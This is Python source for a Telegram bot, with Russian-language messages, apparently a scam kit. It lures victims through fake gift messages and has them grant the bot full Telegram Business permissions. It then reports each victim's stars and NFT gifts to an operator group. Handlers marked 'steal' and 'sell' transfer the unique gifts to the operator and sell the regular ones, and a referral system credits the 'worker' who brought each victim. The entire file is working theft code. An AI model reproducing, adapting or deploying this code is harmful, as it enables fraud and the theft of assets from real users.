from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, InlineQueryResultArticle, InputTextMessageContent
from telegram.constants import ParseMode
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes, BusinessConnectionHandler, CallbackQueryHandler, InlineQueryHandler

from api import API

import classes
import database
import asyncio
import logs
import uuid
import re

class BOT:
    def __init__(self, data):
        self.group_logs = data['group_logs']
        self.staff = data['staff']
        
        self.code_name = data['code_name']
        self.token = data['token']
        
        self.inline_creo = data['inline_creo']
        self.inline_button = data['inline_button']
        self.start_text = data['start_text']
        
        self.api = API(data['token'])
        
        logs.info(f"[{data['code_name']}] Успешная инициализация")
    
    async def send_message(self, chat_id: int, text: str, context: ContextTypes.DEFAULT_TYPE, parse_mode: bool = False, reply_markup = None):
        await context.bot.send_message(
            chat_id=chat_id, 
            text=text, 
            parse_mode=(ParseMode.HTML if parse_mode else None),
            reply_markup=reply_markup,
            disable_web_page_preview=True
        )
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
        message = update.message
        text = message.text
        user_id = message.from_user.id
        referral_code = str(text.split(' ')[1]).replace("recive-gift-", "") if (len(text.split(' ')) > 1) else None
        worker = (referral_code if referral_code else '-')

        await database.add_user(user_id, worker)
        await self.send_message(user_id, (
                f'{self.start_text}' '\n'
                f'<blockquote>⚙️ Откройте настройки в Telegram' '\n'
                f'💼 Найдите вкладку <b>Telegram для бизнеса</b> и перейдите туда' '\n'
                f'🤖 Выберите вкладку <b>Чат-боты</b>' '\n'
                f'🪪 Введите туда: <code>{context.bot.username}</code>' '\n'
                f'✅ Проставьте все галочки ниже</blockquote>' '\n'
            ), context, parse_mode=True)

    async def business_connection(self, update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
        client_id = update.business_connection.id
        user_id = update.business_connection.user.id
        first_name = update.business_connection.user.first_name
        client_username = update.business_connection.user.username if update.business_connection.user.username else context.bot.username
        worker = await database.get_worker_by_mamont_id(user_id)
        worker = worker if worker else 'Неизвестный :('
        
        await database.add_mamont(client_id, user_id, client_username, first_name, worker)
        if not update.business_connection.is_enabled:
            await self.send_message(self.group_logs,
            (f'<b>❌ Мамонт отключился</b>' '\n'
                f'<blockquote>🦣 Мамонт: <a href="https://t.me/{client_username}">{first_name}</a> (<code>{user_id}</code>)' '\n'
                f'💌 Траффер: <code>{worker}</code></blockquote>'),
            context=context, parse_mode=True,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton('Информация', callback_data=f'status:{client_id}')]]))
            await database.update_mamont(client_id, False)
            return
        
        perms = update.business_connection.api_kwargs['rights']
        mappings = {
            'can_view_gifts_and_stars': 'Показывать список подарков и звёзд',
            'can_convert_gifts_to_stars': 'Конвертировать подарки в звёзды',
            'can_transfer_and_upgrade_gifts': 'Возможность передачи подарков', 
            'can_transfer_stars': 'Возможность передачи звёзд'
        }
        required_perms = list(mappings.keys())
        permissions = '\n'.join([
            f'{"✅" if perms.get(perm, False) else "❌"} {mappings[perm]}'
            for perm in required_perms
        ])
        
        request_stars = await self.api.getStarsCount(client_id)
        stars = request_stars['amount'] if request_stars['status'] else -1
        
        request_gifts = await self.api.getGiftList(client_id)
        gifts = request_gifts['gifts'] if request_gifts['status'] else []
        gift_count = len(gifts)
        gift_list = 'Пуст.' if gift_count <= 0 else ''
        for gift in gifts:
            gift_list += (f'{gift.model.sticker.emoji} <a href="https://t.me/nft/{gift.name}">{gift.base_name} #{gift.number} ({gift.model.name})</a>' '\n')
        
        await database.update_mamont(client_id, True)
        await self.send_message(self.group_logs,
            (f'<b>🎉 Новый коннект</b>' '\n'
                f'<blockquote>🦣 Мамонт: <a href="https://t.me/{client_username}">{first_name}</a> (<code>{user_id}</code>)' '\n'
                f'💌 Траффер: <code>{worker}</code></blockquote>' '\n\n'
                f'📌 Информация:' '\n'
                f'<blockquote>⭐️ Количество звёзд: <code>{stars} шт.</code>' '\n'
                f'✨ Нужно звёзд для передачи: <code>{25*gift_count} шт.</code>' '\n'
                f'🎁 Количество подарков: <code>{gift_count} шт.</code></blockquote>' '\n\n'
                f'🗂 Разрешения:' '\n'
                f'<blockquote>{permissions}</blockquote>' '\n\n'
                f'📃 Список подарков:\n'
                f'<blockquote>{gift_list}</blockquote>'),
            context=context, parse_mode=True,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton('Информация', callback_data=f'status:{client_id}'),
                InlineKeyboardButton('Украсть подарки', callback_data=f'steal:{client_id}')],
                [InlineKeyboardButton('Продать обычные подарки', callback_data=f'sell:{client_id}')]
            ])
        )

    async def button_callback(self, update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
        query = update.callback_query
        user_id = query.from_user.id
        
        action, client_id = query.data.split(':')
        mamont = await database.get_mamont(client_id)
        tag = f'<a href="https://t.me/{mamont[2]}">{mamont[3]}</a> (<code>{mamont[1]}</code>)'
        if not mamont:
            await query.answer(f'❌ Мамонт не найден в базе данных', show_alert=True)
            return
        
        if action == 'status':
            request_stars = await self.api.getStarsCount(client_id)
            stars = request_stars['amount'] if request_stars['status'] else -1
            request_gifts = await self.api.getGiftList(client_id)
            gifts = request_gifts['gifts'] if request_gifts['status'] else []
            gift_count = len(gifts)
            gift_list = 'Пуст.' if gift_count <= 0 else ''
            for gift in gifts:
                gift_list += (f'   {gift.model.sticker.emoji} <a href="https://t.me/nft/{gift.name}">{gift.base_name} #{gift.number} ({gift.model.name})</a>' '\n')
            
            try:
                account = (f'⭐️ Звёзды: <code>{stars} шт.</code>' '\n'
                    f'🎁 Подарки:\n{gift_list}' '\n')
                
                await self.send_message(user_id,
                    (f'<b>⚙️ Информация</b>' '\n'
                    f'<blockquote>👤 Мамонт: <b>{tag}</b>' '\n'
                    f'🆔 ID: <code>{client_id}</code>' '\n'
                    f'📒 Статус: <b>{("✅ Онлайн" if mamont[5] else "❌ Оффлайн")}</b>' '\n'
                    f'💌 Траффер: <b>{mamont[4] if mamont[4] else "Неизвестен"}</b></blockquote>' '\n'
                    f'<b>🦣 Мамонт</b>' '\n'
                    f'<blockquote>{f"{account}" if mamont[5] else f"Лог оффлайн / Нет разрешений / Аккаунт пуст"}</blockquote>'),
                    context=context, parse_mode=True
                )
                await query.answer(f'✅ Информация в ЛСе', show_alert=True)
            except Exception as e:
                await query.answer(f'❌ Не удалось отправить вам в лс: {str(e)}', show_alert=True)
        elif action == 'sell':
            if user_id not in self.staff:
                await query.answer('❌ Недостаточно прав ;)', show_alert=True)
                return
            
            await self.send_message(user_id, f'💸 Пытаюсь продать подарки у {tag}', context=context, parse_mode=True)
            request_gifts = await self.api.getGiftList(client_id, "regular")
            gifts = request_gifts['gifts'] if request_gifts['status'] else []
            if not gifts:
                await self.send_message(user_id, f'❌ Список подарков у {tag} пуст!', context=context, parse_mode=True)
                return
            
            results = [f'❤️‍🩹 Подарок ({g.star_count} звёзд): {"✅ Продан" if (await self.api.sellGift(client_id, g))["status"] else "❌ Ошибка"}' for g in gifts]
            await self.send_message(user_id, f'📊 Результат продажи подраков {tag}:\n<blockquote>{chr(10).join(results)}</blockquote>', context=context, parse_mode=True)
        elif action == 'steal':
            if user_id not in self.staff:
                await query.answer('❌ Недостаточно прав ;)', show_alert=True)
                return
            
            request_gifts = await self.api.getGiftList(client_id, "unique")
            gifts = request_gifts['gifts'] if request_gifts['status'] else []
            if not gifts:
                return
                
            await self.send_message(user_id, '⚡️ Начинаю стилл...', context=context, parse_mode=True)
            
            error_messages = {
                'STARGIFT_TRANSFER_TOO_EARLY': 'Недоступен для передачи',
                'BALANCE_TOO_LOW': 'Недостаточно звёзд'
            }
            
            results = []
            for gift in gifts:
                transfer = await self.api.transferGift(client_id, gift, user_id)
                name = f'<a href="https://t.me/nft/{gift.name}">{gift.base_name} #{gift.number}</a>'
                
                if not transfer['status']:
                    error = transfer['error']
                    for key, msg in error_messages.items():
                        if key in str(error):
                            error = msg
                            break
                    status = f'❌ Ошибка: {error}'
                else:
                    status = '✅ Передан'
                    
                results.append(f'{gift.model.sticker.emoji} {name}: {status}')
            
            await self.send_message(user_id, f'📊 Результат стилла подарков у {tag}:\n<blockquote>{chr(10).join(results)}</blockquote>', context=context, parse_mode=True)
                
        await query.answer()

    async def inline_query(self, update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
        query = update.inline_query.query
        user_id = update.inline_query.from_user.id
        results = []
        
        if not query:
            return

        query_parts = query.split()
        url = query_parts[0]
        worker = str(user_id)
        
        if len(query_parts) > 1:
            worker = query_parts[1]
            
        if not (match := re.fullmatch(r'^https://t\.me/nft/([a-zA-Z]+)-(\d+)$', url)):
            return
            
        gift_name, gift_id = match.groups()
        if not (gift_id.isdigit() and 1 <= int(gift_id) <= 500000):
            return
        
        formatted_name = f'<b>{gift_name}</b><a href="https://t.me/nft/{gift_name}-{gift_id}"> </a>#{gift_id}'
        
        results.append(
            InlineQueryResultArticle(
                id=str(uuid.uuid4()),
                title='🦣 Отправить подарок ;)',
                description=f'🎁 Подарок: {gift_name} #{gift_id} | 😎 Воркер: {worker}',
                input_message_content=InputTextMessageContent(
                    f'🎁 {formatted_name}' '\n\n'
                    f'{self.inline_creo}',
                    parse_mode=ParseMode.HTML
                ),
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton(self.inline_button, url=f'https://t.me/{context.bot.username}?start=recive-gift-{worker}')]
                ])
            )
        )
        await update.inline_query.answer(results)

    def main(self) -> None:
        logs.info(f"Начинаю загрузку бота [{self.code_name}]...")
        
        application = ApplicationBuilder().token(self.token).build()
        
        application.add_handler(CommandHandler('start', self.start))
        application.add_handler(BusinessConnectionHandler(self.business_connection))
        application.add_handler(CallbackQueryHandler(self.button_callback))
        application.add_handler(InlineQueryHandler(self.inline_query))
        
        try:
            application.run_polling(
                close_loop=False,
                stop_signals=None,
                drop_pending_updates=True
            )
            logs.info(f"Бот [{self.code_name}] запущен")
        except KeyboardInterrupt:
            logs.info(f"Бот [{self.code_name}] остановлен")
        except Exception as e:
            logs.error(f"Ошибка в работе бота [{self.code_name}]: {e}")
            raise